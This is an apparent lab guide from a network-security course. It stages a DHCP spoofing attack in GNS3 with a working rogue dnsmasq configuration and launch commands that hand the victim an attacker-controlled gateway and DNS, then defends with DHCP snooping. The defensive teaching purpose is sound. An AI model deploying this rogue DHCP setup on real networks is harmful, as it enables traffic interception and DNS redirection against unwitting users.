# DHCP spoofing — attack commands

**Attack goal:** stand up on Kali an **illegitimate DHCP server** that responds before (or instead
of) the legitimate one, and hands the victim a **gateway and DNS controlled by the attacker**. If
PC1 accepts that lease, its outbound traffic goes to the attacker → basis for MITM, DNS redirection, etc.

**What must be demonstrated:** prove that the victim receives the
**attacker's gateway/DNS** — `show ip` on PC1 showing the fake gateway and `DHCP SERVER` = Kali,
plus the lease delivered by the illegitimate server (`dnsmasq` log) and the DORA capture. Seeing
stray DHCP packets is not enough.

> Tool: `dnsmasq` (lightweight DHCP server). Step-by-step walkthrough: `docs/2_reproducible_tutorial.md`, Part 8.

---

## Step 1 — Initial state (baseline)
- PC1 has a **legitimate** lease from the switch: `show ip` → IP `10.0.10.11`, GATEWAY `10.0.10.1`,
  DHCP SERVER `10.0.10.1`.
- Save that output (the "before").

## Step 2 — Running the attack (on Kali)

Configuration file of the illegitimate server: `rogue-dnsmasq.conf` (included in this folder;
explained line by line in `scenarios/dhcp_spoofing/how_it_works.md`). The essentials:

```ini
interface=eth0
bind-interfaces
port=0
dhcp-range=10.0.10.100,10.0.10.150,255.255.255.0,2m
dhcp-option=3,10.0.10.66
dhcp-option=6,10.0.10.66
no-ping
dhcp-authoritative
log-dhcp
```

> dnsmasq does **not** allow comments at the end of a configuration line; they go on their own lines.

Launch it (leaves the log on screen):
```bash
sudo dnsmasq -C rogue-dnsmasq.conf -d
```

Before requesting DHCP, in GNS3 start a capture on the **SW1 Gi0/0 ↔ PC1** link (right-click →
*Start capture*), Wireshark filter `dhcp`.

### 2a. Race with both servers on (realistic scenario)

Repeat **5 times** on PC1 and note who wins each time:
```
PC1> clear ip
PC1> ip dhcp
PC1> show ip
```
- IP `.11–.63`, GATEWAY `10.0.10.1` → the **legitimate** one won.
- IP `.100–.150`, GATEWAY `10.0.10.66` → the **illegitimate** one won.

### 2b. Only the illegitimate server (if the rogue did not win once in 2a)

Simulates that the legitimate server is down or slow. It is **documented** that it was done this way.
```
SW1(config)# no service dhcp
```
Repeat the `clear ip` / `ip dhcp` / `show ip` on PC1.

## Step 3 — Observable effect (the real proof)
**a) On the victim:**
```
PC1> show ip
```
GATEWAY `10.0.10.66` (Kali), DNS `10.0.10.66` and **DHCP SERVER `10.0.10.66`**, with an IP from the range
`.100–.150`. That is the core of the proof: the victim routes through the attacker. Additional
check: `PC1> ping 10.0.20.11` now **fails** (Kali does not forward: the fake gateway is a black
hole; with `ip_forward` it would be a MITM).

**b) On Kali**, the `dnsmasq -d` log shows `DHCPDISCOVER/DHCPOFFER/DHCPREQUEST/DHCPACK` with the
MAC of PC1 and the delivered IP. Save: `evidence/dhcp_spoofing/02_dnsmasq_log.txt`.

**c) Wireshark capture** (PC1's link) of the DORA showing that the accepted OFFER/ACK comes from
Kali's MAC, not the switch's: save as `evidence/dhcp_spoofing/dhcp_rogue.pcapng`.

## Step 4 — Defense
Restore the baseline first (`configure replace nvram:startup-config force`, which also brings back
`service dhcp`). Then apply `defense.md` (DHCP snooping).

## Step 5 — Repeat the same test with the defense active
With `dnsmasq` still running on Kali, repeat the `clear ip` / `ip dhcp` / `show ip` **5 times**:
- PC1 **always** receives the **legitimate** lease (GATEWAY and DHCP SERVER `10.0.10.1`).
- Kali **does not even receive the DISCOVER**: the switch does not forward client messages to an untrusted port,
  so there is no OFFER to drop and the drop counter stays at 0. The capture on PC1's link shows only the switch's DORA.
- To test the other half of the defense, send 5 **unsolicited** OFFERs from Kali
  (`evidence/dhcp_spoofing/07_unsolicited_offer_test.txt`): without snooping the 5 reach PC1; with snooping the switch
  drops them and logs `%DHCP_SNOOPING-5-DHCP_SNOOPING_UNTRUSTED_PORT ... DHCPOFFER` with Kali's MAC.
- Legitimate PC1↔SRV20 connectivity intact.

Switch evidence:
```
SW1# show ip dhcp snooping
SW1# show ip dhcp snooping statistics     ! if the image supports it: drops on the untrusted port
SW1# show ip dhcp snooping binding        ! PC1's legitimate lease
```

## Step 6 — Restore
```bash
# Kali: Ctrl+C in dnsmasq
```
On the switch: `configure replace nvram:startup-config force`. On PC1: `clear ip`, `ip dhcp`.
Re-validate with `lab/baseline_check.md`.
